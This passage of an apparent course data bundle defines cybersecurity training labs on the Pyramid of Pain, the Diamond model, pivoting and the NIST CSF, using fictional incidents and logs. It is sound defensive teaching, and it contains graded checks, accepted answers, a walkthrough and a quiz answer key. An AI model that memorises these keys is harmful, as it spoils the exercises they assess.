today.",icon:"pain"},files:[{path:"/home/learner/events/README",age:0,content:`Attacks on members of the harbour association, one file each.
The same facts are in the window Diamond.
`},{path:"/home/learner/events/harbourline.txt",age:0,content:`Harbourline, 18 November 2026, 01:12
victim          laptop WS-12
infrastructure  203.0.113.50
capability      kit.exe
capability      tar.exe
adversary       works between 01:00 and 03:00
`},{path:"/home/learner/events/calder.txt",age:20,content:`Calder Marine, 28 October 2026, 02:05
victim          two laptops in accounts
infrastructure  203.0.113.50
infrastructure  cdn.tide-update.example
capability      tidesvc.exe
`},{path:"/home/learner/events/seaham.txt",age:15,content:`Seaham Freight, 3 November 2026, 02:40
victim          file server
infrastructure  cdn.tide-update.example
capability      document with a macro, delivery-note
`},{path:"/home/learner/events/fernhill.txt",age:40,content:`Fernhill Bakery, 9 October 2026, 14:20
victim          the only computer in the office
infrastructure  192.0.2.144
capability      tar.exe
adversary       a former employee, he has admitted it
`}],frames:{lanes:[{id:"levels",title:"Trivial to tough",lead:"Ten things that Martin knows about the attacker. Sort them by what the attacker has to do when you recognise them.",cols:[{id:"hash",t:"Hash values",sub:"Trivial"},{id:"ip",t:"IP addresses",sub:"Easy"},{id:"domain",t:"Domain names",sub:"Simple"},{id:"artifact",t:"Network and host artefacts",sub:"Annoying"},{id:"tool",t:"Tools",sub:"Challenging"},{id:"ttp",t:"TTPs",sub:"Tough"}],count:!1,cards:[{id:"sha",t:"SHA-256 of kit.exe: 9f2c...",want:"hash",no:"This is the fingerprint of one exact file."},{id:"md",t:"MD5 of the document delivery-note",want:"hash",no:"MD5 is an old kind of fingerprint."},{id:"addr",t:"203.0.113.50",want:"ip",no:"Four numbers with points."},{id:"net",t:"198.51.100.0/24",want:"ip",no:"This is a whole block of addresses."},{id:"dom",t:"cdn.tide-update.example",want:"domain",no:"This is a name that somebody has registered."},{id:"ua",t:'His program calls itself "Mozila/5.0" in the web log, with one l',want:"artifact",no:"A trace that his program leaves in the network."},{id:"fold",t:"He always puts his files into C:\\Users\\Public\\tide",want:"artifact",no:"A trace that he leaves on the computer. To change it, he must change his program."},{id:"prog",t:"The program kit.exe in all its versions, recognised by its code",want:"tool",no:"Not one file, but the whole tool, however he changes it."},{id:"macro",t:"A program for documents starts a hidden shell",want:"ttp",no:"No name, no address. This describes how he works."},{id:"sched",t:"He packs data with normal tools and sends it to a storage service at night",want:"ttp",no:"This is his way of working. To change it, he must learn something new."}]},{id:"model",title:"Which model?",lead:"You know four models now. Which one helps with which question?",cols:[{id:"kc",t:"Kill chain"},{id:"att",t:"ATT&CK"},{id:"pain",t:"Pyramid of Pain"},{id:"dia",t:"Diamond"}],count:!1,cards:[{id:"far",t:"How far did he get?",want:"kc",no:"You need steps in an order."},{id:"how",t:"How exactly did he stay on the laptop?",want:"att",no:"You need the exact way, with a number."},{id:"worth",t:"Which of our 300 blocked values are worth the work?",want:"pain",no:"You need to know what it costs him when he loses it."},{id:"same",t:"Were these two attacks the same people?",want:"dia",no:"You need to compare who, with what, over what, against whom."},{id:"cover",t:"Which ways of attack do we not notice?",want:"att",no:"You need the map with all ways."},{id:"next",t:"What else has used this server?",want:"dia",no:"You go from one corner to other events. What was that called?"}]}],pain:{slots:2,patience:28800,lead:"The same attacker sends you one wave after the other. Click on the levels that you want to recognise and block, then let the next wave come.",examples:{hash:"9f2c1e..., the fingerprint of kit.exe. He changes one byte.",ip:"203.0.113.50, his server. He rents another one.",domain:"cdn.tide-update.example. He registers a new name, and waits until it works.",artifact:"The word Mozila in his requests, the folder tide. He has to change his program.",tool:"kit.exe in all versions, recognised by its code. He needs another tool, and has to learn it.",ttp:"A document starts a hidden shell. He has to learn a new way of working."}},diamond:{events:[{id:"us",name:"Harbourline",sub:"18 November, 01:12",text:"In the night, somebody signed in to a laptop, loaded a tool, packed documents and sent them away. He was there from 01:12 to 01:46.",cards:[{id:"v",t:"Laptop WS-12",want:"victim"},{id:"i",t:"203.0.113.50",want:"infrastructure"},{id:"k",t:"kit.exe",want:"capability"},{id:"t",t:"tar.exe",want:"capability",yes:"Right. A normal program of Windows, but he used it as a tool."},{id:"a",t:"Works between 01:00 and 03:00",want:"adversary",yes:"Right. Nobody knows his name. But when he works tells you something about him."}]},{id:"calder",name:"Calder Marine",sub:"28 October, 02:05",hidden:!0,text:"Two laptops in accounts called an unknown server every ten minutes. The tool was loaded from a second address.",cards:[{id:"v",t:"Two laptops in accounts",want:"victim"},{id:"i",t:"203.0.113.50",want:"infrastructure"},{id:"d",t:"cdn.tide-update.example",want:"infrastructure"},{id:"k",t:"tidesvc.exe",want:"capability"}]},{id:"seaham",name:"Seaham Freight",sub:"3 November, 02:40",hidden:!0,text:"A mail with a delivery note that nobody had ordered. Three days later the file server was encrypted.",cards:[{id:"v",t:"File server",want:"victim"},{id:"d",t:"cdn.tide-update.example",want:"infrastructure"},{id:"k",t:"Document with a macro, delivery-note",want:"capability"}]},{id:"bakery",name:"Fernhill Bakery",sub:"9 October, 14:20",hidden:!0,text:"In the afternoon, somebody packed the recipes with tar.exe and took them away. A former employee has admitted it.",cards:[{id:"v",t:"The only computer in the office",want:"victim"},{id:"i",t:"192.0.2.144",want:"infrastructure"},{id:"k",t:"tar.exe",want:"capability"},{id:"a",t:"A former employee",want:"adversary"}]}]}},risk:{dossier:{title:"What follows from it?",judge:"Your judgement",empty:"Choose a question.",items:[{id:"link",name:"The bakery",sub:"Same tool, same hand?",tabs:[{t:"Facts",body:"Harbourline and Fernhill Bakery have one thing in common: `tar.exe`.\n\n`tar.exe` belongs to every Windows since 2018."}],ask:[{id:"d",label:"Do these two attacks belong together?",options:["Yes, they share a capability","No. What everybody has connects nobody","Yes, because both lie in October and November"],want:["No. What everybody has connects nobody"],yes:"A shared trace is only worth something when it is rare. Before you connect two events, ask: how many others have this as well?",no:"How many computers in the world have tar.exe?"}]},{id:"who",name:"Who was it?",sub:"The question of Mary",tabs:[{t:"Mary",body:'"So we know now who it was? The newspaper writes that attacks at night always come from the other side of the world."'}],ask:[{id:"d",label:"What do you answer?",options:["Yes, the times prove the country","We know that three attacks belong together. Who sits behind them, we do not know","It was the former employee of the bakery"],want:["We know that three attacks belong together. Who sits behind them, we do not know"],yes:"To name a culprit is called attribution. It needs much more than an address and a time, and both can be faked. For your defence you do not need the name.",no:"What do the shared server and the shared domain prove, and what do they not prove?"}]},{id:"share",name:"What do we pass on?",sub:"The next member of the association",tabs:[{t:"Drafts",body:`A: "Block 203.0.113.50."

B: "A group attacks carriers. It sends delivery notes with macros, a hidden shell loads a tool to C:\\Users\\Public, small requests go out every ten minutes, and data leaves at night to a storage service. On 18 November it used 203.0.113.50 and cdn.tide-update.example."

C: "Be careful, there are attackers."`}],ask:[{id:"d",label:"Which warning helps the most?",options:["A","B","C"],want:["B"],yes:"The way of working lasts for months, the addresses perhaps for days. Together with the date, everybody knows what is what.",no:"How long will the warning be useful? And can somebody build an alarm from it?"}]}]}}},checks:[{id:"hash",title:"Do as Martin did: in the **Pyramid of Pain**, block only *Hash values*, and let three waves come",type:"simulated_state",condition:"pain.with.hash >= 3",see:{t:"The Pyramid of Pain",id:"s-the-pyramid-of-pain"},near:[{k:"if",cond:"pain.wave >= 3",html:"You have blocked something else as well. Press <code>Start again</code>, and choose only <code>Hash values</code>."},{k:"if",cond:"pain.with.hash >= 1",html:"One wave is over. Let more waves come, until there are three."}],hints:["In the pyramid, click on the lowest level, <code>Hash values</code>. Nothing else.","Then press the green button three times. Do not put in new values between the waves.","After every wave, the log on the right says what happened."],learnHtml:"Martin did what nearly everybody does first: he took the fingerprint of the file and blocked it. Do exactly the same here, and look at what the attacker does. The clock at the top shows how much work each side has.",answer:{steps:["After every wave, the log on the right says what happened."]},titleHtml:"Do as Martin did: in the <strong>Pyramid of Pain</strong>, block only <em>Hash values</em>, and let three waves come"},{id:"through",title:"How many of these three waves got through?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"The Pyramid of Pain",id:"s-the-pyramid-of-pain"},near:[{k:"ans",v:"3",html:"The first one was stopped by your block."},{k:"ans",v:"0",html:"Look at the field Got through at the top."}],hints:["The clock at the top has a field <code>Got through</code>.","The first wave was stopped, the second and the third had another fingerprint.","<strong>2</strong> of 3 got through. His extra work: one minute."],learnHtml:"The first wave was stopped, and Martin was happy. Then the attacker changed one byte. How long did he need for that, and how long did your block help you?",answer:{v:"2"},titleHtml:"How many of these three waves got through?"},{id:"levels",title:"Ten things that Martin knows. Sort them by level on the **Sorting Board**",type:"simulated_state",condition:"lane.levels == ok",see:{t:"The Pyramid of Pain",id:"s-the-pyramid-of-pain"},near:[{k:"if",cond:"lane.levels.prog == hash",html:"One fingerprint belongs to one file. Here you recognise the program in all its versions, by its code."},{k:"if",cond:"lane.levels.n >= 8",html:"Nearly. Look at the red cards."}],hints:["Fingerprints at the far left, ways of working at the far right.","An artefact is a trace that his program leaves, for example a spelling mistake. The tool is the program itself, in all versions.","SHA-256 and MD5: hash values. The number and the block: IP addresses. cdn...: domain names. Mozila and the folder: artefacts. kit.exe in all versions: tools. The last two: TTPs."],learnHtml:"What else do you know about him? Quite a lot. Ten things lie on the board. For each of them ask only one question: what must he do, if you recognise it from now on?",answer:{steps:["SHA-256 and MD5: hash values.","The number and the block: IP addresses. cdn...: domain names.","Mozila and the folder: artefacts. kit.exe in all versions: tools.","The last two: TTPs."]},titleHtml:"Ten things that Martin knows. Sort them by level on the <strong>Sorting Board</strong>"},{id:"gone",title:"Start again, and find the block after which the attacker gives up",detail:"You can look after two levels at the same time",type:"simulated_state",condition:"pain.gone",see:{t:"The Pyramid of Pain",id:"s-the-pyramid-of-pain"},near:[{k:"if",cond:"pain.through >= 1",html:"Something got through. Which level cannot be changed in a day?"},{k:"if",cond:"pain.stopped >= 2",html:"You stop him, but it does not hurt him enough yet. Look further up."}],hints:["Press <code>Start again</code> at the top.","Which level describes how he works, and not with what?","Click on <code>TTPs</code>, then let a wave come. A second level beside it does no harm."],learnHtml:"Start again, and choose better this time. You have two places. Somewhere in this pyramid is a level that costs him so much that he would rather look for another victim.",answer:{steps:["Click on <code>TTPs</code>, then let a wave come.","A second level beside it does no harm."]},titleHtml:"Start again, and find the block after which the attacker gives up",detailHtml:"You can look after two levels at the same time"},{id:"cost",title:"How many days does he need to learn a new way of working? The log on the right says it",type:"answer_submitted",prompt:"Days",accept:["21","21 days"],see:{t:"The Pyramid of Pain",id:"s-the-pyramid-of-pain"},near:[{k:"ans",v:"16",html:"This is your own work, in hours. How long does he need?"}],hints:["Look at the last line in the log on the right.","&quot;He needs ... days to change that.&quot;","<strong>21</strong> days. A changed byte cost him one minute."],learnHtml:"Compare the two sides. Your rule for this way of working was the most expensive one for you, sixteen hours. But look at what he would have to invest. The log beside the pyramid has the number.",answer:{v:"21"},titleHtml:"How many days does he need to learn a new way of working? The log on the right says it"},{id:"corners",title:"Now the **Diamond**. Describe the attack on Harbourline: put the five values to the four corners",type:"simulated_state",condition:"dia.us == ok",see:{t:"The diamond model",id:"s-the-diamond-model"},near:[{k:"if",cond:"dia.us == open",html:"Not complete yet, or one value is in the wrong corner. tar.exe is a normal program, but he used it as a tool."}],hints:["Open the window <code>Diamond</code>. Choose a value, then a corner.","What was attacked? Over which server? With which programs? And the last value tells you something about the person.","<code>Laptop WS-12</code>: Victim. <code>203.0.113.50</code>: Infrastructure. <code>kit.exe</code> and <code>tar.exe</code>: Capability. <code>Works between 01:00 and 03:00</code>: Adversary."],learnHtml:"Now another view. Forget the order of events, and look at a single one: the night at Harbourline. Five facts are known. Put each of them to its corner. Then you see what you know, and where your picture is still empty.",answer:{steps:["<code>Laptop WS-12</code>: Victim.","<code>203.0.113.50</code>: Infrastructure.","<code>kit.exe</code> and <code>tar.exe</code>: Capability.","<code>Works between 01:00 and 03:00</code>: Adversary."]},titleHtml:"Now the <strong>Diamond</strong>. Describe the attack on Harbourline: put the five values to the four corners"},{id:"pivot",title:"Go on from the corner Infrastructure: in how many attacks was `203.0.113.50` used?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Pivoting",id:"s-pivoting"},near:[{k:"ans",v:"1",html:"Besides Harbourline there is another one. Search for the address."},{k:"prog",name:"grep"}],hints:["Press the small magnifying glass beside <code>203.0.113.50</code>, or write the address into the field <code>Pivot</code> on the left.","In the terminal: <code>grep -l 203.0.113.50 ~/events/*.txt</code>","Harbourline and Calder Marine: <strong>2</strong>."],learnHtml:"You stand on the corner Infrastructure. One server, one address. Now turn round and ask the other way: who else has met this server? The harbour association has collected the reports of its members.",answer:{v:"2"},titleHtml:"Go on from the corner Infrastructure: in how many attacks was <code>203.0.113.50</code> used?"},{id:"chain",title:"Follow the trail: which third company was attacked over a domain that the second one had met?",type:"answer_submitted",prompt:"Company",accept:["Seaham","Seaham Freight"],see:{t:"Pivoting",id:"s-pivoting"},near:[{k:"ans",v:"Calder Marine",html:"This is the second one. Which third one shares the domain with it?"},{k:"ans",v:"Harbourline",html:"Harbourline has not met this domain. Search for it."},{k:"prog",name:"grep"}],hints:["Click on <code>Calder Marine</code> and look at its values.","Search for <code>cdn.tide-update.example</code>.","The third company is <strong>Seaham Freight</strong>."],learnHtml:"A new event has appeared in your list. It has a trace that Harbourline did not have: a domain. So do the same thing again from there. This is how investigators find attacks of which nobody knew that they belong together.",answer:{v:"Seaham"},titleHtml:"Follow the trail: which third company was attacked over a domain that the second one had met?"},{id:"common",title:"Pivot on `tar.exe` as well. Which company appears now?",type:"answer_submitted",prompt:"Company",accept:["Fernhill","Fernhill Bakery","bakery"],see:{t:"What a link is worth",id:"s-what-a-link-is-worth"},near:[{k:"ans",v:"Harbourline",html:"This is your own event. Which other one has tar.exe?"},{k:"prog",name:"grep"}],hints:["Search for <code>tar.exe</code> in the field <code>Pivot</code>.","In the terminal: <code>grep -l tar.exe ~/events/*.txt</code>","It is <strong>Fernhill Bakery</strong>."],learnHtml:"It works so well that you go on with every value. Try tar.exe. A new company appears. Read its report carefully before you are happy.",answer:{v:"Fernhill"},titleHtml:"Pivot on <code>tar.exe</code> as well. Which company appears now?"},{id:"link",title:"Does this company belong to the same case? Judge it in **What follows from it?**",type:"simulated_state",condition:"case.link == ok",see:{t:"What a link is worth",id:"s-what-a-link-is-worth"},near:[{k:"if",cond:"case.link == open",html:"tar.exe belongs to every Windows. Is that a trace of a special person?"}],hints:["Open the first entry in <code>What follows from it?</code>","How many computers have this program?","No. What everybody has connects nobody."],learnHtml:"Two attacks, the same tool. A tempting thought: the fourth victim of the same group! But look at which tool it is, at the time of the day, and at who has admitted it.",answer:{steps:["No.","What everybody has connects nobody."]},titleHtml:"Does this company belong to the same case? Judge it in <strong>What follows from it?</strong>"},{id:"tell",title:"Two more questions: who was it, and what do we pass on?",type:"simulated_state",condition:"case.who == ok && case.share == ok",see:{t:"What a link is worth",id:"s-what-a-link-is-worth"},near:[{k:"if",cond:"case.who == ok",html:"Now the warning. Which draft can somebody turn into an alarm?"},{k:"if",cond:"case.share == ok",html:"Now the question of Mary."}],hints:["A shared server and a shared domain connect events. Do they name a person?","For the warning: what will still be true in three months?","Mary: three attacks belong together, who sits behind them we do not know. Warning: draft <code>B</code>."],learnHtml:"Two people wait for an answer. Mary wants a name, because the newspaper always has one. And the other members want to know what to look for. In both cases, say what you know, and mark what you do not know.",answer:{steps:["Mary: three attacks belong together, who sits behind them we do not know.","Warning: draft <code>B</code>."]},titleHtml:"Two more questions: who was it, and what do we pass on?"},{id:"models",title:"Four models, six questions. Sort the second board",type:"simulated_state",condition:"lane.model == ok",see:{t:"Four models together",id:"s-four-models-together"},near:[{k:"if",cond:"lane.model.n >= 4",html:"Nearly. Look at the red cards."}],hints:["Second tab of the Sorting Board.","Steps, ways, worth, connections.","How far: Kill chain. How exactly, and which ways we do not notice: ATT&amp;CK. Which values are worth the work: Pyramid of Pain. The same people, and what else has used this server: Diamond."],learnHtml:"You have met four ways to look at an attack in the last labs. None of them is the best one. Sort six questions, and you will know which one to take next time.",answer:{steps:["How far: Kill chain.","How exactly, and which ways we do not notice: ATT&amp;CK.","Which values are worth the work: Pyramid of Pain.","The same people, and what else has used this server: Diamond."]},titleHtml:"Four models, six questions. Sort the second board"}],flags:[],quiz:[{id:"q1",prompt:"You block the hash of a malicious file. What does the attacker need to get past it?",options:["A new server in another country","One changed byte in the file","A new tool, which takes him weeks to write and to test","The help of an employee"],correct:1,explanation:"Any change gives another fingerprint. Programs do that automatically, for every single victim.",promptHtml:"You block the hash of a malicious file. What does the attacker need to get past it?",optionsHtml:["A new server in another country","One changed byte in the file","A new tool, which takes him weeks to write and to test","The help of an employee"],explHtml:"Any change gives another fingerprint. Programs do that automatically, for every single victim."},{id:"q2",prompt:"Then why do people still collect hashes and addresses?",options:["Because the law demands it","They are quick, exact and hardly give false alarms","Because there is nothing better","Because they stay valid for years, once they are in the system"],correct:1,explanation:"An indicator is not useless, only short-lived. It finds the known things at once. For everything new you need the upper levels.",promptHtml:"Then why do people still collect hashes and addresses?",optionsHtml:["Because the law demands it","They are quick, exact and hardly give false alarms","Because there is nothing better","Because they stay valid for years, once they are in the system"],explHtml:"An indicator is not useless, only short-lived. It finds the known things at once. For everything new you need the upper levels."},{id:"q3",prompt:"Which four corners does the diamond model have?",options:["Who, when, where, why","Adversary, capability, infrastructure, victim","Tactic, technique, procedure, group","Prevention, detection, response and recovery after it"],correct:1,explanation:"An adversary uses a capability over an infrastructure against a victim. Every event has all four, even if you do not know one of them yet.",promptHtml:"Which four corners does the diamond model have?",optionsHtml:["Who, when, where, why","Adversary, capability, infrastructure, victim","Tactic, technique, procedure, group","Prevention, detection, response and recovery after it"],explHtml:"An adversary uses a capability over an infrastructure against a victim. Every event has all four, even if you do not know one of them yet."},{id:"q4",prompt:"Two attacks used the same program: PowerShell. What does this prove?",options:["That both victims had no updates","That both attackers bought it from the same seller","Nearly nothing, because everybody uses it","That it was the same group"],correct:2,explanation:"Only rare things connect. A domain that somebody registered for himself is a strong link, a program of Windows is none.",promptHtml:"Two attacks used the same program: PowerShell. What does this prove?",optionsHtml:["That both victims had no updates","That both attackers bought it from the same seller","Nearly nothing, because everybody uses it","That it was the same group"],explHtml:"Only rare things connect. A domain that somebody registered for himself is a strong link, a program of Windows is none."},{id:"q5",prompt:"What does pivoting mean?",options:["To turn an alarm off","To block a value and wait for the next wave","To change from one framework to another one, when the first one does not fit well","To go from one known value to other events that share it"],correct:3,explanation:"You stand on one corner and turn: what else was on this server? Which other victim met this tool? So one event becomes a campaign.",promptHtml:"What does pivoting mean?",optionsHtml:["To turn an alarm off","To block a value and wait for the next wave","To change from one framework to another one, when the first one does not fit well","To go from one known value to other events that share it"],explHtml:"You stand on one corner and turn: what else was on this server? Which other victim met this tool? So one event becomes a campaign."}],groups:[{title:"What hurts him?",checks:["hash","through","levels","gone","cost"]},{title:"Four corners",checks:["corners","pivot","chain","common","link"]},{title:"What we do with it",checks:["tell","models"]}],walk:`<ol>
<li>Pyramid of Pain: click on <code>Hash values</code>, then three times on the button for the next wave.</li>
<li>Only the first one was stopped: 2 got through.</li>
<li>Board: two fingerprints, two addresses, one domain, two artefacts, one tool, two ways of working.</li>
<li><code>Start again</code>, click on <code>TTPs</code>, let one wave come: he gives up.</li>
<li>He needs 21 days.</li>
<li>Diamond: WS-12 is the victim, 203.0.113.50 the infrastructure, kit.exe and tar.exe the capability, the working hours belong to the adversary.</li>
<li>Pivot on 203.0.113.50: Harbourline and Calder Marine, so 2.</li>
<li>Pivot on cdn.tide-update.example: Seaham Freight.</li>
<li>Pivot on tar.exe: Fernhill Bakery.</li>
<li>No. What everybody has connects nobody.</li>
<li>We do not know who it is. Pass on draft B.</li>
<li>Second board: one card for the kill chain, two for ATT&amp;CK, one for the pyramid, two for the diamond.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which of your alarms hurt an attacker, and which only tickle him</li>
<li>The four corners of an attack</li>
<li>How to get from one event to the next one: pivoting</li>
<li>What a shared trace proves, and what it does not</li>
</ul>
<h2 id="s-indicators">Indicators</h2>
<p>When you have seen an attack, you know things about the attacker: a file, an address, a name. Such a thing by which you can recognise him again is called an <strong>indicator of compromise</strong>, or <strong>IOC</strong>. You put it on a list, and your systems look for it.</p>
<p>This works at once, and nearly without false alarms. But the attacker notices that he does not get through any more. Then he changes something, and your list is old. The question is only: how much work is it for him?</p>
<h2 id="s-the-pyramid-of-pain">The Pyramid of Pain</h2>
<p>In 2013, the security expert David Bianco drew a pyramid. At the bottom are the things that an attacker changes in a second, at the top the things that really hurt him:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Level</th>
<th>Example</th>
<th>To change it, he must</th>
<th>In his words</th>
</tr>
</thead>
<tbody><tr>
<td><strong>TTPs</strong></td>
<td>A document starts a hidden shell</td>
<td>learn another way of working</td>
<td>Tough</td>
</tr>
<tr>
<td><strong>Tools</strong></td>
<td>One program in all its versions</td>
<td>find or write another one, and learn it</td>
<td>Challenging</td>
</tr>
<tr>
<td><strong>Network and host artefacts</strong></td>
<td>A mistake in his User-Agent, a folder that he always uses</td>
<td>change his program</td>
<td>Annoying</td>
</tr>
<tr>
<td><strong>Domain names</strong></td>
<td>cdn.tide-update.example</td>
<td>register a new name, pay, wait</td>
<td>Simple</td>
</tr>
<tr>
<td><strong>IP addresses</strong></td>
<td>203.0.113.50</td>
<td>rent another server, use a proxy</td>
<td>Easy</td>
</tr>
<tr>
<td><strong>Hash values</strong></td>
<td>The SHA-256 of a file</td>
<td>change one byte</td>
<td>Trivial</td>
</tr>
</tbody></table></div>
<p>The lower levels are not useless. They are quick to use and very exact. But whoever only collects hashes and addresses runs behind the attacker forever. For the price of a few minutes of his time, he costs you hours.</p>
<p>The upper levels take you longer: a rule for a way of working must be written, tested and looked after, as you did in the last lab. But it still works in a year.</p>
<p>(The times in the simulation are examples, to show the difference between the levels.)</p>
<h2 id="s-the-diamond-model">The diamond model</h2>
<p>The second classic, also from 2013, was made by Sergio Caltagirone, Andrew Pendergast and Christopher Betz. It says: every single event of an attack has four corners.</p>
<ul>
<li><strong>Adversary:</strong> who? Often you only know habits, such as his working hours.</li>
<li><strong>Capability:</strong> with what? Malware, tools, tricks.</li>
<li><strong>Infrastructure:</strong> over what? Servers, addresses, domains, mail accounts.</li>
<li><strong>Victim:</strong> against whom? A person, a computer, a company.</li>
</ul>
<p>In one sentence: an <em>adversary</em> uses a <em>capability</em> over some <em>infrastructure</em> against a <em>victim</em>.</p>
<p>A normal program can be a capability too, if he uses it as a tool. And if you do not know a corner, leave it empty. An empty corner is a question, not a mistake.</p>
<h2 id="s-pivoting">Pivoting</h2>
<p>The four corners are connected. You stand on one of them and ask: <em>what else</em> belongs to it? This is called a <strong>pivot</strong>, a turn:</p>
<ul>
<li>What else has talked to this address?</li>
<li>Which other victims have met this file?</li>
<li>Which other domains were registered in the same way?</li>
</ul>
<pre><code>grep -l 203.0.113.50 ~/events/*.txt        which reports have this address?
</code></pre>
<p>In the window Diamond, a small magnifying glass stands beside every value that is in the right corner. You can also write a value into the field on the left. New events appear in the list.</p>
<p>So one event becomes two, then three. Several events that belong together are called a <strong>campaign</strong>.</p>
<h2 id="s-what-a-link-is-worth">What a link is worth</h2>
<p>Two attacks with the same trace do not always belong together. Ask: <strong>how rare is this trace?</strong></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Shared</th>
<th>Worth</th>
</tr>
</thead>
<tbody><tr>
<td>A domain that somebody registered for himself</td>
<td>Strong</td>
</tr>
<tr>
<td>A tool that is not public</td>
<td>Strong</td>
</tr>
<tr>
<td>An address</td>
<td>Medium. Servers are rented, and next week somebody else has it</td>
</tr>
<tr>
<td>A tool that everybody can download</td>
<td>Weak</td>
</tr>
<tr>
<td>A program of Windows</td>
<td>Nothing</td>
</tr>
</tbody></table></div>
<p>And even three connected attacks do not tell you <em>who</em> sits behind them. To name a person, group or country is called <strong>attribution</strong>. It needs many kinds of evidence, and traces can be faked: a time, a language, a foreign word in the code. For your defence you do not need a name. You need to know how he works.</p>
<h2 id="s-four-models-together">Four models together</h2>
<p>You now have four tools for the same subject. They do not compete:</p>
<ul>
<li><strong>Kill chain:</strong> how far did he get?</li>
<li><strong>ATT&amp;CK:</strong> how exactly did he do it, and would we notice it?</li>
<li><strong>Pyramid of Pain:</strong> which of our alarms are worth the work?</li>
<li><strong>Diamond:</strong> which events belong together?</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html" target="_blank" rel="noopener noreferrer">David Bianco: The Pyramid of Pain</a></li>
<li><a href="https://apps.dtic.mil/sti/pdfs/ADA586960.pdf" target="_blank" rel="noopener noreferrer">The Diamond Model of Intrusion Analysis (PDF)</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"08-nist-csf",title:"The NIST Cybersecurity Framework",summary:"Six words for the whole security of a company. Read the framework, look honestly at Harbourline today, decide where it should be in a year, and choose the three things that come first. At the end you have the two pages that the insurer asked for.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["nist csf","governance","profile","tiers","gap analysis","evidence"],objectives:["Name the six functions of the CSF 2.0 and what belongs to them","Read an identifier such as PR.DS-11","Rate a company with evidence instead of feelings","Choose priorities from a current and a target profile","Explain what the CSF does not do"],standards:{nist:["CSWP 29"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["csf","terminal","lanes","dossier","mailbox","guide"],open:["csf"],banner:!1,notify:{title:"Two pages for the insurer",body:"Mary: Harbour Mutual wants to see where we stand today and where we want to be in a year. Paige says there is a framework for exactly this. I have collected what I know about nine points. The files are in the folder evidence.",icon:"csf"},files:[{path:"/home/learner/evidence/README",age:0,content:`inventory.csv   our list of computers, last changed in March
network.log     computers that were really in the network yesterday (date, time, name, hardware address, IP)
backup.log      backups since September
`},{path:"/home/learner/evidence/inventory.csv",age:240,content:`name,user,bought
WS-01,nora,2022
WS-02,martin,2023
WS-03,paige,2024
WS-04,lily,2022
WS-05,tyler,2022
WS-06,owen,2021
WS-07,jason,2021
WS-08,grace,2022
WS-09,dylan,2022
WS-10,ruth,2025
WS-11,colin,2022
WS-12,mary,2024
WS-13,frank,2021
WS-14,helen,2024
WS-15,peter,2024
WS-16,susan,2024
WS-17,walter,2024
WS-18,edith,2024
WS-19,simon,2025
WS-20,carol,2022
WS-21,roger,2024
WS-22,alice,2021
WS-23,keith,2024
WS-24,joan,2022
SRV-1,servers,2021
SRV-2,servers,2023
files01,servers,2025
web01,servers,2024
`},{path:"/home/learner/evidence/network.log",age:0,content:`2026-11-17 08:55 WS-15 02:42:d0:a8:68:7c 10.20.4.100
2026-11-17 15:29 WS-11 02:42:1c:af:68:80 10.20.4.101
2026-11-17 17:37 WS-21 02:42:07:43:61:10 10.20.4.102
2026-11-17 13:18 WS-07 02:42:df:a3:65:fe 10.20.4.103
2026-11-17 14:22 WS-08 02:42:be:ab:65:03 10.20.4.104
2026-11-17 12:08 WS-01 02:42:b9:a0:65:fc 10.20.4.105
2026-11-17 08:48 WS-06 02:42:4c:a2:65:fd 10.20.4.106
2026-11-17 15:06 files01 02:42:03:aa:e5:33 10.20.4.107
2026-11-17 14:44 WS-16 02:42:89:ad:68:7f 10.20.4.108
2026-11-17 11:44 WS-25 02:42:bb:3c:61:0c 10.20.4.109
2026-11-17 11:41 PRN-3 02:42:33:27:92:15 10.20.4.110
2026-11-17 13:32 WS-09 02:42:51:ad:65:04 10.20.4.111
2026-11-17 15:12 WS-19 02:42:b4:bb:68:88 10.20.4.112
2026-11-17 10:09 WS-13 02:42:42:b2:68:82 10.20.4.113
2026-11-17 11:33 WS-20 02:42:74:41:61:0f 10.20.4.114
2026-11-17 10:32 WS-12 02:42:d5:b3:68:83 10.20.4.115
2026-11-17 16:04 WS-02 02:42:00:9c:65:f9 10.20.4.116
2026-11-17 18:57 SRV-1 02:42:f4:3a:f7:b4 10.20.4.117
2026-11-17 14:58 WS-23 02:42:2d:46:61:12 10.20.4.118
2026-11-17 17:34 WS-22 02:42:9a:44:61:11 10.20.4.119
2026-11-17 09:22 NAS-YARD 02:42:74:e5:fa:cb 10.20.4.120
2026-11-17 09:58 WS-04 02:42:72:a5:65:ff 10.20.4.121
2026-11-17 06:18 web01 02:42:e6:ca:74:72 10.20.4.122
2026-11-17 11:14 WS-10 02:42:af:b0:68:81 10.20.4.123
2026-11-17 10:02 WS-24 02:42:28:3b:61:0b 10.20.4.124
2026-11-17 12:16 WS-05 02:42:05:a7:65:00 10.20.4.125
2026-11-17 12:19 SRV-2 02:42:ad:3f:f7:b7 10.20.4.126
2026-11-17 17:57 WS-14 02:42:63:aa:68:7d 10.20.4.127
2026-11-17 12:11 WS-18 02:42:47:bd:68:89 10.20.4.128
`},{path:"/home/learner/evidence/backup.log",age:0,content:`2026-09-01 02:00 backup files01 ok 212 GB
2026-09-02 02:00 backup files01 ok 212 GB
2026-09-03 02:00 backup files01 ok 212 GB
2026-09-03 02:00 backup web01 failed, disk full
2026-09-13 02:00 backup files01 ok 212 GB
2026-09-14 02:00 backup files01 ok 212 GB
2026-09-14 10:15 restore-test files01 ok 40 files compared, protocol signed by martin
2026-09-15 02:00 backup files01 ok 212 GB
2026-10-01 02:00 backup files01 ok 212 GB
2026-10-02 02:00 backup files01 ok 212 GB
2026-10-30 02:00 backup files01 ok 212 GB
2026-10-31 02:00 backup files01 ok 212 GB
2026-11-01 02:00 backup files01 ok 212 GB
2026-11-02 02:00 backup files01 ok 212 GB
2026-11-15 02:00 backup files01 ok 212 GB
2026-11-16 02:00 backup files01 ok 212 GB
2026-11-17 02:00 backup files01 ok 212 GB
